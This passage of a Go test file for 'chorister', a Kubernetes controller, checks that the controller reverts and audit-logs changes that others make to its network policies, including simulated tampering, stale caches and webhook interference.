/*
Copyright 2026.

Licensed under the Apache License, Version 2.0 (the "License");
you may not use this file except in compliance with the License.
You may obtain a copy of the License at

    http://www.apache.org/licenses/LICENSE-2.0

Unless required by applicable law or agreed to in writing, software
distributed under the License is distributed on an "AS IS" BASIS,
WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
See the License for the specific language governing permissions and
limitations under the License.
*/

package controller

import (
	"context"
	"encoding/json"
	goerrors "errors"
	"fmt"
	"reflect"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"
	appsv1 "k8s.io/api/apps/v1"
	authorizationv1 "k8s.io/api/authorization/v1"
	autoscalingv2 "k8s.io/api/autoscaling/v2"
	corev1 "k8s.io/api/core/v1"
	networkingv1 "k8s.io/api/networking/v1"
	policyv1 "k8s.io/api/policy/v1"
	rbacv1 "k8s.io/api/rbac/v1"
	apierrors "k8s.io/apimachinery/pkg/api/errors"
	"k8s.io/apimachinery/pkg/api/meta"
	"k8s.io/apimachinery/pkg/api/resource"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"k8s.io/apimachinery/pkg/apis/meta/v1/unstructured"
	"k8s.io/apimachinery/pkg/runtime"
	"k8s.io/apimachinery/pkg/runtime/schema"
	"k8s.io/apimachinery/pkg/types"
	"k8s.io/apimachinery/pkg/util/intstr"
	"k8s.io/client-go/rest"
	"k8s.io/utils/ptr"
	"sigs.k8s.io/controller-runtime/pkg/client"
	"sigs.k8s.io/controller-runtime/pkg/client/interceptor"
	"sigs.k8s.io/controller-runtime/pkg/controller/controllerutil"
	"sigs.k8s.io/controller-runtime/pkg/reconcile"

	choristerv1alpha1 "github.com/chorister-dev/chorister/api/v1alpha1"
	"github.com/chorister-dev/chorister/config/admission"
	"github.com/chorister-dev/chorister/internal/compiler"
)

var _ = Describe("Changes by others", func() {
	var (
		log    *switchLogger
		writes []string // of network rules, by chorister
		c      client.WithWatch
		run    int
		apps   *ChoApplicationReconciler // remembers something from one time to the next
		// databases are those of StackGres, whose CRDs the other tests go without.
		databases []*unstructured.Unstructured
		// behind says that the cache has no memberships yet. ending is a binding whose
		// membership goes while somebody asks for that.
		behind bool
		ending *rbacv1.RoleBinding
		full   bool // the API server takes no new policy
		// webhook is somebody else's, which changes policies on their way in.
		webhook func(policy *unstructured.Unstructured)
	)
	BeforeEach(func() {
		run++
		log, writes, apps = &switchLogger{}, nil, nil
		// As chorister itself: the admission rules refuse what it does to anybody else.
		own := rest.CopyConfig(cfg)
		own.Impersonate = rest.ImpersonationConfig{UserName: "system:serviceaccount:cho-system:chorister-controller-manager",
			Groups: []string{"system:serviceaccounts:cho-system", "system:masters"},
			Extra:  map[string][]string{"authentication.kubernetes.io/pod-name": {"chorister-0"}}}
		direct, err := client.NewWithWatch(own, client.Options{Scheme: k8sClient.Scheme()})
		Expect(err).NotTo(HaveOccurred())
		note := func(verb string, o client.Object) {
			if u, ok := o.(*unstructured.Unstructured); ok && strings.HasSuffix(u.GetKind(), "NetworkPolicy") {
				writes = append(writes, verb+" "+u.GetKind()+"/"+u.GetName())
			}
		}
		databases, behind, ending, full, webhook = nil, false, nil, false, nil
		c = interceptor.NewClient(direct, interceptor.Funcs{
			Get: func(ctx context.Context, c client.WithWatch, key client.ObjectKey, o client.Object, options ...client.GetOption) error {
				notFound := apierrors.NewNotFound(schema.GroupResource{Resource: "chodomainmemberships"}, key.Name)
				if _, cached := o.(*choristerv1alpha1.ChoDomainMembership); cached && behind {
					return notFound
				}
				if o.GetObjectKind().GroupVersionKind().Kind == "ChoDomainMembership" && ending != nil {
					Expect(client.IgnoreNotFound(c.Delete(ctx, ending))).To(Succeed())
					return notFound
				}
				if u, ok := o.(*unstructured.Unstructured); ok && u.GroupVersionKind() == sgClusterGVK {
					for _, database := range databases {
						if client.ObjectKeyFromObject(database) == key {
							database.DeepCopyInto(u)
							return nil
						}
					}
				}
				return c.Get(ctx, key, o, options...)
			},
			Create: func(ctx context.Context, c client.WithWatch, o client.Object, options ...client.CreateOption) error {
				if u, ok := o.(*unstructured.Unstructured); ok && full && strings.HasSuffix(u.GetKind(), "NetworkPolicy") {
					return apierrors.NewTooManyRequestsError("no new policy")
				}
				note("create", o)
				if u, ok := o.(*unstructured.Unstructured); ok && webhook != nil {
					webhook(u)
				}
				return c.Create(ctx, o, options...)
			},
			Update: func(ctx context.Context, c client.WithWatch, o client.Object, options ...client.UpdateOption) error {
				note("update", o)
				if u, ok := o.(*unstructured.Unstructured); ok && webhook != nil {
					webhook(u)
				}
				return c.Update(ctx, o, options...)
			},
		})
	})

	newApp := func() *choristerv1alpha1.ChoApplication {
		app := &choristerv1alpha1.ChoApplication{
			ObjectMeta: metav1.ObjectMeta{Name: fmt.Sprintf("drift%d", run), Namespace: "default"},
			Spec: choristerv1alpha1.ChoApplicationSpec{
				Owners: []string{"a@example.com"},
				Policy: choristerv1alpha1.ApplicationPolicy{
					Compliance: "essential",
					Promotion:  choristerv1alpha1.PromotionPolicy{RequiredApprovers: 1, AllowedRoles: []string{"org-admin"}},
					Network: &choristerv1alpha1.AppNetworkPolicy{
						Egress:  &choristerv1alpha1.EgressPolicy{Allowlist: []choristerv1alpha1.EgressTarget{{Host: "api.example.com", Port: 443}}},
						Ingress: &choristerv1alpha1.IngressPolicy{AllowAnonymousRoutes: true, AllowedIdPs: []choristerv1alpha1.IdPReference{{Issuer: "https://i.example.com"}}},
					},
				},
				Domains: []choristerv1alpha1.DomainSpec{
					{Name: "pay", Consumes: []choristerv1alpha1.ConsumeRef{{Domain: "auth", Services: []string{"api"}, Port: 8080}}},
					{Name: "auth", Supplies: &choristerv1alpha1.SupplySpec{Services: []string{"api"}, Port: 8080}},
				},
			},
		}
		Expect(k8sClient.Create(ctx, app)).To(Succeed())
		approved(app)
		return app
	}
	newSandbox := func(app string) *choristerv1alpha1.ChoSandbox {
		sandbox := &choristerv1alpha1.ChoSandbox{ObjectMeta: metav1.ObjectMeta{Name: app + "-al", Namespace: "default"},
			Spec: choristerv1alpha1.ChoSandboxSpec{Application: app, Domain: "pay", Name: "al", Owner: "a@example.com"}}
		Expect(k8sClient.Create(ctx, sandbox)).To(Succeed())
		return sandbox
	}
	newNetwork := func(app string) *choristerv1alpha1.ChoNetwork {
		network := &choristerv1alpha1.ChoNetwork{ObjectMeta: metav1.ObjectMeta{Name: "out", Namespace: app + "-pay"}, Spec: choristerv1alpha1.ChoNetworkSpec{
			Application: app, Domain: "pay", Egress: &choristerv1alpha1.NetworkEgressSpec{Allowlist: []string{"api.example.com"}},
			Ingress: &choristerv1alpha1.NetworkIngressSpec{From: "internet", Port: 8080, Auth: &choristerv1alpha1.NetworkAuthSpec{JWT: &choristerv1alpha1.JWTAuthSpec{JWKSUri: "https://i.example.com/k", Issuer: "https://i.example.com"}},
				Routes: []choristerv1alpha1.NetworkRouteSpec{{Path: "/open", Auth: "none"}, {Path: "/closed"}}}}}
		Expect(k8sClient.Create(ctx, network)).To(Succeed())
		// It belongs in production because of this promotion.
		content, err := promotionContent{{"ChoNetwork", network}}.summary()
		Expect(err).NotTo(HaveOccurred())
		promoted := &choristerv1alpha1.ChoApplication{}
		Expect(k8sClient.Get(ctx, client.ObjectKey{Namespace: "default", Name: app}, promoted)).To(Succeed())
		promoted.Status.Promoted = map[string]choristerv1alpha1.LastPromotion{"pay": {Request: app + "-out",
			Resources: []choristerv1alpha1.PromotedComponent{{PromotedResource: content.Resources[0], UID: string(network.UID)}}}}
		Expect(k8sClient.Status().Update(ctx, promoted)).To(Succeed())
		return network
	}
	policies := &PolicyGuard{}
	reconcileOnce := func(obj client.Object) error {
		var r reconcile.Reconciler
		c := SavesStatus(c) // as in cmd/main.go
		switch obj.(type) {
		case *choristerv1alpha1.ChoApplication:
			if apps == nil {
				apps = &ChoApplicationReconciler{Scheme: c.Scheme()}
			}
			apps.Client, apps.AuditLogger = c, log
			r = apps
		case *choristerv1alpha1.ChoSandbox:
			r = &ChoSandboxReconciler{Client: c, Scheme: c.Scheme(), AuditLogger: log}
		case *choristerv1alpha1.ChoNetwork:
			r = &ChoNetworkReconciler{Client: everythingPromoted{c}, Scheme: c.Scheme(), AuditLogger: log}
		case *choristerv1alpha1.ChoCluster:
			r = &ChoClusterReconciler{Client: c, Scheme: c.Scheme(), AuditLogger: log, Policies: policies}
		}
		_, err := r.Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(obj)})
		ExpectWithOffset(2, k8sClient.Get(ctx, client.ObjectKeyFromObject(obj), obj)).To(Succeed())
		return err
	}
	// settle reconciles until everything is done, and once more to see that it is: a
	// version that still changes would wake the controller for ever.
	settle := func(obj client.Object) {
		for range 3 {
			ExpectWithOffset(1, reconcileOnce(obj)).To(Succeed())
		}
		version, before := obj.GetResourceVersion(), len(writes)
		ExpectWithOffset(1, reconcileOnce(obj)).To(Succeed())
		ExpectWithOffset(1, obj.GetResourceVersion()).To(Equal(version))
		ExpectWithOffset(1, writes[before:]).To(BeEmpty())
	}
	// said returns "action: what" of the events about the network since the last call.
	said := func() []string {
		out := []string{}
		for _, e := range log.GetEvents() {
			if strings.HasPrefix(e.Details[heldDetail], byChorister) {
				ExpectWithOffset(1, e.Details).NotTo(HaveKey("client"), "chorister wrote that one, and accuses nobody of it")
			}
			switch e.Action {
			case actionRulesChanged:
				Expect(e.Actor).To(Equal(auditActorUnknown))
				out = append(out, e.Domain+": "+e.Details["changed"])
			case actionForeignFound, actionForeignGone:
				out = append(out, e.Domain+": "+e.Action+" "+e.Details["policy"])
			case onlyPromoted.found, onlyPromoted.gone:
				out = append(out, e.Domain+": "+e.Action+" "+e.Details["component"])
			case onlyMemberships.found, onlyMemberships.gone:
				if e.Action == onlyMemberships.found {
					ExpectWithOffset(1, e.Details["found"]).To(And(ContainSubstring(`"roleRef":{`), ContainSubstring(`"subjects":[{`)))
				}
				out = append(out, e.Domain+": "+e.Action+" "+e.Details["binding"])
			case actionEmptied:
				Expect(e.Actor).To(Equal(auditActorController), "nobody is accused")
				out = append(out, e.Domain+": "+e.Action+" "+e.Details[heldDetail])
			case "AdmissionRulesMissing", "AdmissionRulesRestored", "AdmissionRulesUpdated", "AdmissionRulesRecorded", "WebhooksRecorded", "WebhooksMissing", "WebhooksRestored", "WebhooksUpdated":
				out = append(out, e.Action+" "+e.Details["problems"])
			}
		}
		log.Events = nil
		return out
	}
	deny := func(namespace string) *networkingv1.NetworkPolicy {
		policy := &networkingv1.NetworkPolicy{}
		ExpectWithOffset(1, k8sClient.Get(ctx, keyOf(namespace, "default-deny"), policy)).To(Succeed())
		return policy
	}
	cilium := func(kind, namespace, name string) *unstructured.Unstructured {
		o := &unstructured.Unstructured{}
		o.SetGroupVersionKind(schema.GroupVersionKind{Group: "cilium.io", Version: "v2", Kind: kind})
		o.SetNamespace(namespace)
		o.SetName(name)
		o.Object["spec"] = map[string]any{"endpointSelector": map[string]any{}, "egress": []any{map[string]any{"toEntities": []any{"all"}}}}
		return o
	}
	httpRoute := func() *unstructured.Unstructured {
		route := &unstructured.Unstructured{}
		route.SetGroupVersionKind(httpRouteKind)
		return route
	}
	isolated := func(conditions []metav1.Condition) metav1.Condition {
		found := meta.FindStatusCondition(conditions, conditionNetworkIsolated)
		ExpectWithOffset(1, found).NotTo(BeNil())
		return *found
	}
	// putsBack is a webhook that doesn't let anybody take something out of o once it is being deleted.
	putsBack := func(o client.Object) func(*unstructured.Unstructured) {
		before, err := runtime.DefaultUnstructuredConverter.ToUnstructured(o)
		ExpectWithOffset(1, err).NotTo(HaveOccurred())
		return func(u *unstructured.Unstructured) {
			for _, field := range []string{"spec", "subjects"} {
				if was := before[field]; was != nil && u.GetName() == o.GetName() && u.GetDeletionTimestamp() != nil {
					u.Object[field] = runtime.DeepCopyJSONValue(was)
				}
			}
		}
	}
	open := func(policy *networkingv1.NetworkPolicy) {
		policy.Spec.Egress = []networkingv1.NetworkPolicyEgressRule{{}}
		ExpectWithOffset(1, k8sClient.Update(ctx, policy)).To(Succeed())
	}

	It("are undone in the policies of domains and sandboxes, and recorded once", func() {
		app := newApp()
		settle(app)
		sandbox := newSandbox(app.Name)
		settle(sandbox)
		Expect(said()).To(BeEmpty(), "what chorister writes itself is no change by others")

		for namespace, obj := range map[string]client.Object{app.Name + "-pay": app, app.Name + "-pay-sandbox-al": sandbox} {
			By("one that was opened, and one that is gone")
			open(deny(namespace))
			Expect(k8sClient.Delete(ctx, cilium("CiliumNetworkPolicy", namespace, "allow-dns"))).To(Succeed())
			Expect(reconcileOnce(obj)).To(Succeed())
			Expect(deny(namespace).Spec.Egress).To(BeEmpty())
			Expect(k8sClient.Get(ctx, keyOf(namespace, "allow-dns"), cilium("CiliumNetworkPolicy", "", ""))).To(Succeed())
			Expect(log.GetEvents()[len(log.GetEvents())-1].Details).To(HaveKeyWithValue("found.NetworkPolicy.default-deny", ContainSubstring(`"egress":[{}]`)))
			Expect(log.GetEvents()[len(log.GetEvents())-1].Details).To(And(HaveKeyWithValue("altered.NetworkPolicy.default-deny", "spec.egress"),
				HaveKeyWithValue("values.NetworkPolicy.default-deny", `[{"field":"spec.egress","is":"[{}]","was":"not there"}]`)))
			Expect(log.GetEvents()[len(log.GetEvents())-1].Details).To(And(HaveKeyWithValue("client", HavePrefix("somebody "+underOurName)), HaveKeyWithValue("from", MatchRegexp(`^20\S+Z$`))),
				"these tests write under the name of chorister's program, and it has no record of that")
			settle(obj)
			Expect(said()).To(Equal([]string{fmt.Sprintf("pay: CiliumNetworkPolicy %[1]s/allow-dns was deleted. chorister put it back; "+
				"NetworkPolicy %[1]s/default-deny was changed. chorister put it back", namespace)}))

			By("one that somebody else opens, and that somebody only labels after that")
			policy := deny(namespace)
			policy.Spec.Egress = []networkingv1.NetworkPolicyEgressRule{{}}
			Expect(k8sClient.Update(ctx, policy, client.FieldOwner("mallory"))).To(Succeed())
			aPast()
			policy = deny(namespace)
			policy.Labels["note"] = harmless
			Expect(k8sClient.Update(ctx, policy, client.FieldOwner("innocent"))).To(Succeed())
			Expect(reconcileOnce(obj)).To(Succeed())
			Expect(log.GetEvents()[len(log.GetEvents())-1].Details).To(HaveKeyWithValue("client", MatchRegexp(`^mallory at 20\S+Z$`)))
			settle(obj)
			Expect(said()).To(HaveLen(1))

			By("the same again is another event, also if only the labels change")
			policy = deny(namespace)
			policy.Labels = nil
			Expect(k8sClient.Update(ctx, policy)).To(Succeed())
			settle(obj)
			Expect(deny(namespace).Labels).To(HaveKey(labelApplication))
			Expect(said()).To(HaveLen(1))

			By("without waiting for the audit log, which gets the events later, in order")
			log.broken = true
			open(deny(namespace))
			Expect(reconcileOnce(obj)).To(MatchError(ContainSubstring("audit write failed")))
			Expect(deny(namespace).Spec.Egress).To(BeEmpty())
			Expect(k8sClient.Delete(ctx, deny(namespace))).To(Succeed())
			Expect(reconcileOnce(obj)).To(MatchError(ContainSubstring("audit write failed")))
			Expect(deny(namespace).Spec.Egress).To(BeEmpty())
			log.broken = false
			settle(obj)
			Expect(said()).To(Equal([]string{fmt.Sprintf("pay: NetworkPolicy %s/default-deny was changed. chorister put it back", namespace),
				fmt.Sprintf("pay: NetworkPolicy %s/default-deny was deleted. chorister put it back", namespace)}))
		}
	})

	It("don't keep a namespace open until the audit log is back when the first try to undo them fails", func() {
		app := newApp()
		app.Spec.Domains = append(app.Spec.Domains, choristerv1alpha1.DomainSpec{Name: "old"})
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		settle(app)
		app.Annotations = map[string]string{choristerv1alpha1.IsolateAnnotationPrefix + "auth": "true"}
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		settle(app)
		app.Spec.Domains = app.Spec.Domains[:2] // The namespace of the third one stays until the log has that.
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		log.broken = true
		waits := MatchError(ContainSubstring("audit write failed"))
		Expect(reconcileOnce(app)).To(waits)

		type rule struct{ namespace, name string }
		closing := []rule{{"pay", "default-deny"}, {"auth", "default-deny"}, {"auth", "isolated"}, {"old", "default-deny"}}
		opening := rule{"pay", "allow-dns"}
		policy := func(r rule) client.Object {
			if r.name == "default-deny" {
				return &networkingv1.NetworkPolicy{ObjectMeta: metav1.ObjectMeta{Namespace: app.Name + "-" + r.namespace, Name: r.name}}
			}
			return cilium("CiliumNetworkPolicy", app.Name+"-"+r.namespace, r.name)
		}
		isThere := func(r rule) bool {
			o := policy(r)
			err := k8sClient.Get(ctx, client.ObjectKeyFromObject(o), o)
			ExpectWithOffset(1, client.IgnoreNotFound(err)).To(Succeed())
			return err == nil
		}
		for _, r := range append(closing, opening) {
			Expect(k8sClient.Delete(ctx, policy(r))).To(Succeed(), "%v", r)
		}
		full = true
		Expect(reconcileOnce(app)).To(MatchError(ContainSubstring("no new policy")))
		full = false
		Expect(reconcileOnce(app)).To(waits)
		for _, r := range closing {
			Expect(isThere(r)).To(BeTrue(), "%v closes, so it is back", r)
		}
		Expect(isThere(opening)).To(BeFalse(), "what opens a path waits for the log")
		version := app.ResourceVersion
		Expect(reconcileOnce(app)).To(waits)
		Expect(app.ResourceVersion).To(Equal(version), "nothing changes any more")

		By("and what somebody does to the second one is on record too")
		for _, r := range closing {
			Expect(k8sClient.Delete(ctx, policy(r))).To(Succeed())
		}
		Expect(reconcileOnce(app)).To(waits)
		log.broken = false
		settle(app)
		Expect(isThere(opening)).To(BeTrue())
		failed := "%s was deleted. chorister could not put it back at once: Too many requests: no new policy"
		again := "%s was deleted. chorister put it back"
		name := func(r rule) string {
			kind := "CiliumNetworkPolicy "
			if r.name == "default-deny" {
				kind = "NetworkPolicy "
			}
			return kind + app.Name + "-" + r.namespace + "/" + r.name
		}
		Expect(said()).To(ConsistOf(
			"pay: "+fmt.Sprintf(failed, name(opening)), "pay: "+fmt.Sprintf(failed, name(closing[0])),
			"auth: "+fmt.Sprintf(failed, name(closing[2])), "auth: "+fmt.Sprintf(failed, name(closing[1])),
			"old: "+fmt.Sprintf(failed, name(closing[3])),
			"pay: "+fmt.Sprintf(again, name(closing[0])),
			"auth: "+fmt.Sprintf(again, name(closing[2]))+"; "+fmt.Sprintf(again, name(closing[1])),
			"old: "+fmt.Sprintf(again, name(closing[3]))))
	})

	It("have no time and a doubtful name if chorister wrote the rule after the time that it says, or nobody had made it yet", func() {
		exactClocks()
		app := newApp()
		settle(app)
		namespace := app.Name + "-pay"
		changed := func(policy client.Object, change func(), says func() time.Time) (by string, details map[string]string) {
			aPast()
			change()
			Expect(k8sClient.Update(ctx, policy, client.FieldOwner("mallory"))).To(Succeed())
			at := says()
			forged(policy, "mallory", at)
			Expect(k8sClient.Update(ctx, policy, client.FieldOwner("mallory2"))).To(Succeed())
			settle(app)
			details = log.GetEvents()[len(log.GetEvents())-1].Details
			Expect(said()).To(HaveLen(1))
			return "innocent at " + at.UTC().Format(time.RFC3339), details
		}
		By("a rule of chorister, which it has put back since it made it")
		aPast()
		aPast()
		open(deny(namespace))
		settle(app)
		said()
		policy := deny(namespace)
		wrote := lastWrite(policy).Time.Time
		Expect(wrote).To(BeTemporally(">", policy.CreationTimestamp.Add(time.Second)))
		by, details := changed(policy, func() { policy.Spec.Egress = []networkingv1.NetworkPolicyEgressRule{{}} }, func() time.Time { return wrote.Add(-time.Second) })
		Expect(details).To(And(Not(HaveKey("from")),
			HaveKeyWithValue("client", by+" (before chorister itself wrote this, at "+wrote.UTC().Format(time.RFC3339)+", so neither the name nor the time can be relied on)")))

		By("one of somebody else")
		mine := cilium("CiliumNetworkPolicy", namespace, "mine")
		Expect(k8sClient.Create(ctx, mine, client.FieldOwner("mallory"))).To(Succeed())
		settle(app)
		said()
		made := mine.GetCreationTimestamp()
		by, details = changed(mine, func() { mine.SetLabels(map[string]string{"note": harmless}) }, func() time.Time { return made.Add(-48 * time.Hour) })
		Expect(details).To(And(Not(HaveKey("from")),
			HaveKeyWithValue("client", by+" (before this object was made, at "+made.UTC().Format(time.RFC3339)+", so neither the name nor the time can be relied on)")))
	})

	It("are not blamed on anybody when another version of chorister looks at more of a rule", func() {
		app := newApp()
		settle(app)
		namespace := app.Name + "-pay"
		mine := cilium("CiliumNetworkPolicy", namespace, "mine")
		Expect(k8sClient.Create(ctx, mine)).To(Succeed())
		settle(app)
		said()
		otherVersion := func(recorded string) string {
			parts := strings.Split(recorded, ".")
			ExpectWithOffset(1, parts).To(HaveLen(3))
			return strings.TrimSuffix(parts[0], stateFormat) + "0." + parts[1] + ".other"
		}
		for _, states := range []map[string]string{app.Status.Rules.Written, app.Status.Rules.Foreign} {
			Expect(states).NotTo(BeEmpty())
			for key, recorded := range states {
				states[key] = otherVersion(recorded)
			}
		}
		Expect(k8sClient.Status().Update(ctx, app)).To(Succeed())

		By("but the change that somebody made in the meantime is")
		policy := &networkingv1.NetworkPolicy{}
		Expect(k8sClient.Get(ctx, keyOf(namespace, "allow-same-namespace"), policy)).To(Succeed())
		policy.Labels = nil
		Expect(k8sClient.Update(ctx, policy)).To(Succeed())
		open(deny(namespace))
		settle(app)
		Expect(said()).To(Equal([]string{"pay: NetworkPolicy " + namespace + "/default-deny was changed. chorister put it back"}))
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(policy), policy)).To(Succeed())
		Expect(policy.Labels).To(HaveKey(labelApplication))
	})

	It("are not made up when chorister itself changes the policies", func() {
		app := newApp()
		settle(app)
		app.Spec.Domains[0].Consumes = nil
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		settle(app)
		app.Annotations = map[string]string{choristerv1alpha1.IsolateAnnotationPrefix + "pay": "true"}
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		settle(app)
		app.Annotations = nil
		app.Spec.Domains = app.Spec.Domains[1:]
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		settle(app)
		Expect(said()).To(BeEmpty())

		By("not even when it was stopped before it could save what it wrote")
		app.Spec.Domains[0].Sensitivity = "restricted"
		app.Spec.Domains = append(app.Spec.Domains, choristerv1alpha1.DomainSpec{Name: "web",
			Consumes: []choristerv1alpha1.ConsumeRef{{Domain: "auth", Services: []string{"api"}, Port: 8080}}})
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		whole := c
		killed := 0
		for lives := range 12 {
			writesLeft := lives
			c = interceptor.NewClient(whole.(client.WithWatch), interceptor.Funcs{SubResourceUpdate: func(ctx context.Context, c client.Client, sub string, o client.Object, options ...client.SubResourceUpdateOption) error {
				if writesLeft--; writesLeft < 0 {
					return fmt.Errorf("killed")
				}
				return c.SubResource(sub).Update(ctx, o, options...)
			}})
			if reconcileOnce(app) != nil {
				killed++
			}
		}
		Expect(killed).To(BeNumerically(">", 1))
		c = whole
		settle(app)
		Expect(said()).To(BeEmpty())
	})

	It("don't count when the cache is behind", func() {
		app := newApp()
		settle(app)
		old := app.DeepCopy()
		app.Spec.Domains[0].Consumes = nil
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		settle(app)
		open(deny(app.Name + "-pay")) // The old version would explain this, but not only this.

		stale := interceptor.NewClient(c.(client.WithWatch), interceptor.Funcs{Get: func(ctx context.Context, c client.WithWatch, key client.ObjectKey, o client.Object, options ...client.GetOption) error {
			if cached, ok := o.(*choristerv1alpha1.ChoApplication); ok {
				old.DeepCopyInto(cached)
				return nil
			}
			return c.Get(ctx, key, o, options...)
		}})
		_, err := (&ChoApplicationReconciler{Client: stale, Scheme: c.Scheme(), AuditLogger: log}).Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(app)})
		Expect(err).To(MatchError(ContainSubstring("the cache has an older version")))
		Expect(said()).To(BeEmpty())
		Expect(k8sClient.Get(ctx, keyOf(app.Name+"-pay", "allow-egress-to-auth-8080"), &networkingv1.NetworkPolicy{})).NotTo(Succeed())
		settle(app)
		Expect(said()).To(HaveLen(1))
	})

	It("aren't called put back when something changes them again on their way in", func() {
		app := newApp()
		settle(app)
		Expect(said()).To(BeEmpty())
		const name = "allow-ingress-from-pay-8080"
		webhook = func(policy *unstructured.Unstructured) {
			if policy.GetName() == name {
				Expect(unstructured.SetNestedSlice(policy.Object, []any{map[string]any{}}, "spec", "ingress")).To(Succeed())
			}
		}
		policy := &networkingv1.NetworkPolicy{}
		Expect(k8sClient.Get(ctx, keyOf(app.Name+"-auth", name), policy)).To(Succeed())
		policy.Spec.Ingress = []networkingv1.NetworkPolicyIngressRule{{}}
		Expect(k8sClient.Update(ctx, policy)).To(Succeed())
		settle(app)
		what := " NetworkPolicy " + app.Name + "-auth/" + name
		Expect(said()).To(Equal([]string{
			"auth:" + what + " was changed. chorister wrote it as declared, but something changed it again on its way into the cluster",
			"auth: ForeignNetworkPolicyFound" + what}))
	})

	It("don't go round in circles when something changes them on their way in", func() {
		app := newApp()
		const name = "allow-ingress-from-pay-8080"
		rule := keyOf(app.Name+"-auth", name)
		webhook = func(policy *unstructured.Unstructured) {
			if policy.GetName() == name {
				Expect(unstructured.SetNestedSlice(policy.Object, []any{map[string]any{}}, "spec", "ingress")).To(Succeed())
			}
		}
		// waited lets the minute pass that chorister waits between two tries.
		waited := func() {
			GinkgoHelper()
			Expect(app.Status.Rules.Tried).To(HaveLen(1))
			for key, tried := range app.Status.Rules.Tried {
				declared, _, _ := strings.Cut(tried, "/")
				app.Status.Rules.Tried[key] = declared + "/" + time.Now().Add(-uneditedInterval).Format(time.RFC3339)
			}
			Expect(k8sClient.Status().Update(ctx, app)).To(Succeed())
		}
		settle(app)
		what := " NetworkPolicy " + app.Name + "-auth/" + name
		Expect(said()).To(Equal([]string{"auth: ForeignNetworkPolicyFound" + what}))
		Expect(isolated(app.Status.Conditions).Status).To(Equal(metav1.ConditionFalse))
		policy := &networkingv1.NetworkPolicy{}
		Expect(k8sClient.Get(ctx, rule, policy)).To(Succeed())
		result, err := apps.Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(app)})
		Expect(err).NotTo(HaveOccurred())
		Expect(result.RequeueAfter).To(And(BeNumerically(">", 0), BeNumerically("<=", uneditedInterval)))

		By("trying again after a minute")
		waited()
		writes = nil
		settle(app)
		Expect(writes).To(Equal([]string{"update NetworkPolicy/" + name}))
		Expect(said()).To(BeEmpty())

		By("putting it there at once if it is gone")
		Expect(k8sClient.Delete(ctx, policy)).To(Succeed())
		settle(app)
		Expect(k8sClient.Get(ctx, rule, policy)).To(Succeed())
		Expect(said()).To(Equal([]string{"auth: ForeignNetworkPolicyGone" + what, "auth: ForeignNetworkPolicyFound" + what}))

		By("closing at once what isn't declared any more")
		consumes := app.Spec.Domains[0].Consumes
		app.Spec.Domains[0].Consumes = nil
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		log.broken = true
		Expect(reconcileOnce(app)).NotTo(Succeed())
		Expect(k8sClient.Get(ctx, rule, policy)).NotTo(Succeed())
		log.broken = false
		settle(app)
		Expect(app.Status.Rules.Tried).To(BeEmpty())
		Expect(said()).To(Equal([]string{"auth: ForeignNetworkPolicyGone" + what}))
		app.Spec.Domains[0].Consumes = consumes
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		settle(app)
		Expect(said()).To(Equal([]string{"auth: ForeignNetworkPolicyFound" + what}))

		By("ending when nothing changes it any more")
		webhook = nil
		waited()
		settle(app)
		Expect(said()).To(Equal([]string{"auth: ForeignNetworkPolicyGone" + what}))
		Expect(isolated(app.Status.Conditions).Status).To(Equal(metav1.ConditionTrue))
		Expect(app.Status.Rules.Tried).To(BeEmpty())
	})

	It("don't fill the audit log when they come again and again", func() {
		app := newApp()
		settle(app)
		Expect(said()).To(BeEmpty())
		namespace := app.Name + "-pay"
		mine := cilium("CiliumNetworkPolicy", namespace, "mine")
		there, gone := "pay: ForeignNetworkPolicyFound CiliumNetworkPolicy "+namespace+"/mine", "pay: ForeignNetworkPolicyGone CiliumNetworkPolicy "+namespace+"/mine"
		putThere := func() {
			GinkgoHelper()
			mine.SetResourceVersion("")
			mine.SetUID("")
			Expect(k8sClient.Create(ctx, mine)).To(Succeed())
			Expect(reconcileOnce(app)).To(Succeed())
		}
		takeAway := func() {
			GinkgoHelper()
			Expect(k8sClient.Delete(ctx, mine)).To(Succeed())
			Expect(reconcileOnce(app)).To(Succeed())
		}
		// waited lets ten minutes pass.
		waited := func() {
			GinkgoHelper()
			for thing, r := range app.Status.Rules.Repeated {
				r.Last = metav1.NewTime(time.Now().Add(-repeatInterval))
				app.Status.Rules.Repeated[thing] = r
			}
			Expect(k8sClient.Status().Update(ctx, app)).To(Succeed())
			Expect(reconcileOnce(app)).To(Succeed())
		}
		repeated := func() (all []string) {
			for _, e := range log.GetEvents() {
				if how, _, _ := strings.Cut(e.Details["repeated"], " since "); how != "" {
					all = append(all, how)
				}
			}
			return all
		}
		for range 20 {
			putThere()
			takeAway()
		}
		all := said()
		Expect(all).To(HaveLen(11))
		Expect(all[10]).To(Equal(there), "The log must not say that it is over while it comes back again and again")
		result, err := apps.Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(app)})
		Expect(err).NotTo(HaveOccurred())
		Expect(result.RequeueAfter).To(Equal(encryptionCheckInterval), "sooner than repeatInterval, when it lets out what waits")

		By("saying how often it was")
		waited()
		Expect(repeated()).To(Equal([]string{"14 times"}))
		Expect(said()).To(Equal([]string{gone}))
		putThere()
		Expect(said()).To(Equal([]string{there}))
		takeAway()
		Expect(said()).To(BeEmpty())

		By("and at once what is new about it")
		mine.Object["spec"].(map[string]any)["egress"] = []any{map[string]any{"toEntities": []any{"world"}}}
		putThere()
		Expect(said()).To(Equal([]string{gone, there}))
